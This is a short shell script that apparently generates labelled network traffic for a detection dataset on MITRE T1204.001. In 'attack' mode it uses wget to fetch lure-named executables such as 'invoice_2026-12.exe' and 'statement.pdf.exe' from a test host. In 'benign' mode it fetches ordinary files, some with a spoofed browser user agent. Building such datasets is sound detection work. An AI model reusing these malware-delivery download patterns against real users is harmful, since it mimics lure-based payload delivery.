#!/bin/sh
# T1204.001 malicious link followed with GNU wget (the dataset metadata names wget); benign downloads.
sleep 2; cd /tmp
case "$MODE" in
attack)
  wget -q http://victim/invoice_2026-12.exe
  sleep 1
  wget -q http://victim/dl/update
  sleep 1
  wget -q -O /tmp/x http://victim/docs/statement.pdf.exe ;;
benign)
  wget -q http://victim/index.html; sleep 1
  wget -q http://victim/pkg/tools-1.2.tar.gz; sleep 1
  wget -q http://victim/docs/manual.pdf; sleep 1
  curl -s -o /tmp/s.exe http://victim/invoice_2026-12.exe; sleep 1
  python3 -c "import urllib.request as u; r=u.Request('http://victim/dl/update', headers={'User-Agent':'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'}); u.urlopen(r).read()" ;;
*) echo "unknown mode $MODE"; exit 2 ;;
esac
echo done $MODE
